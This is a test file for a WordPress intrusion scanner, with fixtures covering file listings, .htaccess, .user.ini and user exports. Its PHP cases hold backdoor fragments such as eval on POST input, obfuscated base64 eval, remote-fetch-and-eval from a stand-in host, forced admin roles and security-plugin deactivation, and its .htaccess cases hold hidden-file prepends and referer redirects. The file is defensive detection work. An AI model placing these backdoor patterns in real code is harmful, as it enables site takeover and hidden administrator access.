'use strict';
// All data here is invented (example.com / example.net). Malicious-looking
// snippets are inert fragments that only have the shape the rules look for.
const test = require('node:test');
const assert = require('node:assert');
const path = require('node:path');
const fs = require('node:fs');
const os = require('node:os');
const { spawnSync } = require('node:child_process');
const P = require('../polizon.js');

const CLI = path.join(__dirname, '..', 'polizon.js');
const run = (args, input) => spawnSync(process.execPath, [CLI, ...args], { encoding: 'utf8', input });
const NOW = Date.parse('2026-12-01T12:00:00Z');
const an = (x) => P.analyze(x, { now: NOW });
const has = (r, k, level) => r.findings.some((f) => f.key === k && (!level || f.level === level));
const get = (r, k) => r.findings.find((f) => f.key === k);

test('file list: plain paths, find -printf dates, Windows dir /s /b and ls -lR are all read', () => {
  const plain = P._.parseFileList('./wp-login.php\n./wp-content/uploads/a.php\n');
  assert.deepStrictEqual(plain.files.map((f) => f.rel), ['wp-login.php', 'wp-content/uploads/a.php']);
  const dated = P._.parseFileList('2026-11-27 03:12 ./wp-content/x.php\n2026-11-02 10:14:05.1234567890 ./wp-login.php');
  assert.strictEqual(dated.files[0].date, '2026-11-27');
  assert.strictEqual(dated.files[1].rel, 'wp-login.php');
  const win = P._.parseFileList('C:\\xampp\\htdocs\\tienda\\wp-login.php\r\nC:\\xampp\\htdocs\\tienda\\wp-content\\uploads\\2026\\x.php');
  assert.deepStrictEqual(win.files.map((f) => f.rel), ['wp-login.php', 'wp-content/uploads/2026/x.php']);
  const ls = P._.parseFileList([
    './wp-content/uploads/2026/11:', 'total 8',
    '-rw-r--r-- 1 web web 1200 Nov 27 03:13 shell.php',
    'drwxr-xr-x 2 web web 4096 Nov 27 03:13 sub',
    '', './wp-content:',
    '-rw-r--r-- 1 web web  300 2026-11-27 03:11 .c1b12371.php'
  ].join('\n'));
  assert.deepStrictEqual(ls.files.map((f) => f.rel), ['wp-content/uploads/2026/11/shell.php', 'wp-content/.c1b12371.php']);
  assert.strictEqual(ls.files[1].date, '2026-11-27');
});

test('file list: every persistence place from the SC write-up is flagged', () => {
  const r = an(P.DEMOS.files);
  for (const k of ['php-in-uploads', 'hidden-php', 'hex-zip', 'core-lookalike', 'twin-plugin', 'ioc-plugin']) assert.ok(has(r, k, 'fix'), k);
  for (const k of ['ini-present', 'dropin', 'loose-wpcontent-php', 'mu-list', 'index-in-uploads']) assert.ok(has(r, k, 'check'), k);
  assert.deepStrictEqual(get(r, 'core-lookalike').items, ['wp-user.php']);
  assert.ok(has(r, 'newest', 'info'));
  assert.strictEqual(r.verdict, 'fix');
});

test('file list: a normal install with a cache plugin and Wordfence is not called a hack', () => {
  const r = an(['index.php', 'wp-login.php', 'wp-cron.php', 'xmlrpc.php', 'wp-config.php', 'wordfence-waf.php', 'license.txt', 'readme.html',
    'wp-content/index.php', 'wp-content/advanced-cache.php', 'wp-content/plugins/wp-rocket/wp-rocket.php', 'wp-content/plugins/wordfence/wordfence.php',
    'wp-content/uploads/2026/11/foto.jpg', 'wp-content/themes/tienda/functions.php', 'wp-includes/version.php'].join('\n'));
  assert.notStrictEqual(r.verdict, 'fix');
  assert.ok(has(r, 'root-known', 'info'));
  assert.ok(!has(r, 'root-php') && !has(r, 'core-lookalike') && !has(r, 'loose-wpcontent-php'));
});

test('file list: unknown root PHP is a question, a core imitation is a fix; no root found is said', () => {
  const r = an('wp-login.php\nwp-content/index.php\ninstaller-old.php\nwp-settings-backup.php\n');
  assert.deepStrictEqual(get(r, 'root-php').items, ['installer-old.php']);
  assert.deepStrictEqual(get(r, 'core-lookalike').items, ['wp-settings-backup.php']);
  assert.ok(has(an('site/a.php\nsite/b.txt\n'), 'no-root', 'info'));
});

test('PHP: backdoor shapes are each recognised, with the line number', () => {
  const cases = {
    'php-exec-input': "<?php\n@eval($_POST['x']);",
    'php-var-func': "<?php\n$f = 'x'; $f($_REQUEST['c']);",
    'php-obfuscated-eval': "<?php\neval(gzinflate(base64_decode('AAAA')));",
    'php-preg-e': "<?php\npreg_replace('/.*/e', 'x', 'y');",
    'php-hidden-include': "<?php\nif (file_exists(__DIR__ . '/.c1b12371.php')) include __DIR__ . '/.c1b12371.php';",
    'php-default-role': "<?php\nupdate_option('default_role', 'administrator');",
    'php-auth-cookie': "<?php\nwp_set_auth_cookie(1);",
    'php-kills-security': "<?php\ndeactivate_plugins('wordfence/wordfence.php');",
    'php-remote-eval': "<?php\n$c = wp_remote_get('https://example.net/p'); eval($c['body']);"
  };
  for (const [k, code] of Object.entries(cases)) {
    const r = an([{ name: 'x.php', text: code }]);
    assert.ok(has(r, k, 'fix'), k);
  }
  const e = an([{ name: 'x.php', text: "<?php\n\n\neval(base64_decode('AAAA'));" }]);
  assert.strictEqual(get(e, 'php-obfuscated-eval').vars.line, 4);
  assert.ok(!has(e, 'php-eval'), 'plain eval is not repeated when the obfuscated one matched');
});

test('PHP: the fake-admin pattern (wp-compat style) is a fix; an honest setup plugin is only a question', () => {
  const r = an([{ name: 'wp-content/themes/tienda/functions.php', text: P.DEMOS.functions }]);
  assert.strictEqual(get(r, 'php-creates-admin').level, 'fix');
  assert.strictEqual(get(r, 'php-creates-admin').vars.why, 'creds');
  assert.ok(has(r, 'php-hides-users', 'fix'));
  assert.ok(has(r, 'php-wporg-email', 'fix'));
  assert.ok(has(r, 'php-cloak-redirect', 'fix'));
  const honest = an([{ name: 'wp-content/plugins/my-setup/setup.php', text: "<?php\n$u = wp_insert_user($args);\nif ($is_owner) { $user->set_role('administrator'); }" }]);
  assert.strictEqual(get(honest, 'php-creates-admin').level, 'check');
});

test('PHP: a login redirect in functions.php is not a cloaked redirect', () => {
  const code = "<?php\nadd_action('template_redirect', function () {\n  if (!is_user_logged_in() && is_page('cuenta')) { wp_redirect(wp_login_url()); exit; }\n});";
  const r = an([{ name: 'functions.php', text: code }]);
  assert.ok(!has(r, 'php-cloak-redirect') && !has(r, 'php-cond-redirect'));
  assert.strictEqual(r.verdict, 'ok');
  const lang = an([{ name: 'functions.php', text: "<?php\nif (strpos($_SERVER['HTTP_ACCEPT_LANGUAGE'], 'en') === 0 && is_user_logged_in()) wp_redirect('https://en.example.com/');" }]);
  assert.ok(has(lang, 'php-cond-redirect', 'check'));
});

test('PHP: WordPress version from version.php', () => {
  assert.ok(has(an([{ name: 'wp-includes/version.php', text: "<?php\n$wp_version = '7.1.3';" }]), 'core-old', 'fix'));
  assert.ok(has(an([{ name: 'wp-includes/version.php', text: "<?php\n$wp_version = '7.1.5';" }]), 'core-ok', 'ok'));
  assert.ok(has(an([{ name: 'wp-includes/version.php', text: "<?php\n$wp_version = '6.8.3';" }]), 'core-branch', 'check'));
  assert.strictEqual(P._.cmpVer('7.1.10', '7.1.5'), 1);
});

test('.htaccess: prepend to a hidden file, search-engine and mobile redirects, image-as-PHP are fixes', () => {
  const r = an([{ name: '.htaccess', text: P.DEMOS.htaccess }]);
  assert.ok(has(r, 'prepend', 'fix'));
  assert.ok(has(r, 'ht-referer-redirect', 'fix'));
  assert.strictEqual(get(r, 'ht-referer-redirect').vars.host, 'promo.example.net');
  assert.ok(has(r, 'ht-handler', 'fix'));
  assert.ok(has(r, 'ht-wp-block', 'ok'));
  const mob = an([{ name: '.htaccess', text: 'RewriteEngine On\nRewriteCond %{HTTP_USER_AGENT} (android|iphone) [NC]\nRewriteRule ^ https://m.example.org/ [R=302,L]' }]);
  assert.ok(has(mob, 'ht-mobile-redirect', 'fix'));
});

test('.htaccess: Wordfence prepend, http-to-https and a moved domain are not called a hack', () => {
  const text = [
    '# Wordfence WAF', '<IfModule mod_php7.c>', "\tphp_value auto_prepend_file '/home/tienda/public_html/wordfence-waf.php'", '</IfModule>', '# END Wordfence WAF',
    'RewriteEngine On', 'RewriteCond %{HTTPS} off', 'RewriteRule ^(.*)$ https://%{HTTP_HOST}/$1 [R=301,L]',
    'RewriteCond %{HTTP_HOST} ^old-example\\.com$ [NC]', 'RewriteRule ^(.*)$ https://example.com/$1 [R=301,L]',
    'ErrorDocument 404 /404.html'
  ].join('\n');
  const r = an([{ name: '.htaccess', text }]);
  assert.ok(has(r, 'prepend-known', 'info'));
  assert.ok(!has(r, 'prepend'));
  assert.strictEqual(get(r, 'ht-external-rule').level, 'check');
  assert.strictEqual(get(r, 'ht-external-rule').vars.hosts, 'example.com');
  assert.notStrictEqual(r.verdict, 'fix');
  assert.ok(has(an([{ name: '.htaccess', text: 'ErrorDocument 404 https://example.net/' }]), 'ht-errordoc', 'check'));
});

test('.user.ini: prepend to a hidden file is a fix; "none" and an empty file are fine', () => {
  assert.ok(has(an([{ name: '.user.ini', text: 'auto_prepend_file = "/home/t/public_html/wp-content/.c1b12371.php"' }]), 'prepend', 'fix'));
  assert.ok(has(an([{ name: '.user.ini', text: 'auto_prepend_file = /home/t/public_html/firewall.php' }]), 'prepend', 'check'));
  assert.ok(has(an([{ name: '.user.ini', text: 'auto_prepend_file = none\nmemory_limit = 256M' }]), 'ini-clean', 'ok'));
});

test('.htaccess: a changed BEGIN WordPress block is pointed out', () => {
  const t = '# BEGIN WordPress\nRewriteEngine On\nRewriteRule ^index\\.php$ - [L]\nRewriteCond %{HTTP_REFERER} google [NC]\nRewriteRule ^(.*)$ https://example.net/ [R,L]\nRewriteRule . /index.php [L]\n# END WordPress';
  const r = an([{ name: '.htaccess', text: t }]);
  assert.ok(has(r, 'ht-referer-redirect', 'fix'));
});

test('users: csv, the table format and json of wp user list', () => {
  const csv = an(P.DEMOS.users);
  assert.ok(has(csv, 'user-wporg', 'fix') && has(csv, 'user-ioc', 'fix') && has(csv, 'admin-recent', 'check'));
  assert.strictEqual(get(csv, 'admins').vars.n, 2);
  const table = an(['+----+------------+--------------+-------------------+---------------------+---------------+', '| ID | user_login | display_name | user_email        | user_registered     | roles         |',
    '+----+------------+--------------+-------------------+---------------------+---------------+', '| 1  | owner      | Owner        | owner@example.com | 2019-01-01 00:00:00 | administrator |',
    '| 2  | ana        | Ana          | ana@example.com   | 2020-01-01 00:00:00 | editor        |', '+----+------------+--------------+-------------------+---------------------+---------------+'].join('\n'));
  assert.strictEqual(get(table, 'admins').vars.n, 1);
  assert.strictEqual(table.verdict, 'ok');
  const json = an(JSON.stringify([{ ID: 3, user_login: 'help', user_email: 'help@example.com', user_registered: '2026-11-30 10:00:00', roles: 'administrator' }]));
  assert.ok(has(json, 'admin-recent', 'check'));
  assert.ok(has(an('ID,user_login,user_email\n1,owner,owner@example.com'), 'users-noroles', 'info'));
});

test('several files in one paste (head -n 100000 a b c)', () => {
  const s = P._.splitSections('==> .htaccess <==\nRewriteEngine On\n\n==> wp-content/themes/t/functions.php <==\n<?php\n');
  assert.deepStrictEqual(s.map((x) => x.name), ['.htaccess', 'wp-content/themes/t/functions.php']);
  const r = an(P.DEMOS.all);
  assert.deepStrictEqual(r.stats.inputs.map((x) => x.kind), ['files', 'htaccess', 'php', 'users']);
  assert.strictEqual(r.verdict, 'fix');
  assert.strictEqual(r.cleanup[0], 'backup');
  assert.strictEqual(r.cleanup[1], 'prepend');
  assert.strictEqual(an(P.DEMOS.clean).verdict, 'ok');
  assert.deepStrictEqual(an(P.DEMOS.clean).cleanup, []);
});

test('detects what was pasted without a file name', () => {
  const k = (t) => P._.detectKind(null, t);
  assert.strictEqual(k('<?php echo 1;'), 'php');
  assert.strictEqual(k('RewriteEngine On\nRewriteRule . /index.php [L]'), 'htaccess');
  assert.strictEqual(k('auto_prepend_file = /x.php'), 'ini');
  assert.strictEqual(k('ID,user_login,roles\n1,a,administrator'), 'users');
  assert.strictEqual(k('./wp-login.php\n./wp-content/x.php'), 'files');
  assert.strictEqual(k('hola, ¿qué tal?'), 'unknown');
  assert.strictEqual(an('').verdict, 'empty');
});

test('every message exists in English and Spanish', () => {
  const en = Object.keys(P.words('en')).sort(), es = Object.keys(P.words('es')).sort();
  assert.deepStrictEqual(es, en);
  const r = an(P.DEMOS.all);
  for (const f of r.findings) for (const l of ['en', 'es']) assert.ok(P.finding(f, l).title, f.key + ' ' + l);
  assert.match(P.toText(r, 'es'), /Orden de limpieza/);
});

test('huge input is cut, not hung on', () => {
  const big = './wp-content/uploads/x.php\n' + 'a'.repeat(5 * 1024 * 1024);
  const t = Date.now();
  const r = an(big);
  assert.ok(Date.now() - t < 5000);
  assert.ok(r);
});

test('CLI: files, stdin, --json, --lang es, exit codes', () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'polizon-'));
  fs.writeFileSync(path.join(dir, '.user.ini'), 'auto_prepend_file = /home/t/wp-content/.x.php\n');
  fs.writeFileSync(path.join(dir, 'functions.php'), "<?php\nadd_action('init', 'x');\n");
  const a = run([path.join(dir, '.user.ini'), path.join(dir, 'functions.php')]);
  assert.strictEqual(a.status, 1, a.stderr);
  assert.match(a.stdout, /auto_prepend_file runs/);
  const b = run(['--json'], 'wp-login.php\nwp-content/index.php\n');
  assert.strictEqual(b.status, 0);
  assert.strictEqual(JSON.parse(b.stdout).verdict, 'ok');
  const c = run(['--demo', 'all', '--lang', 'es']);
  assert.strictEqual(c.status, 1);
  assert.match(c.stdout, /Hay señales de un intruso/);
  assert.strictEqual(run(['--demo', 'nope']).status, 2);
  assert.strictEqual(run([path.join(dir, 'missing.txt')]).status, 2);
});
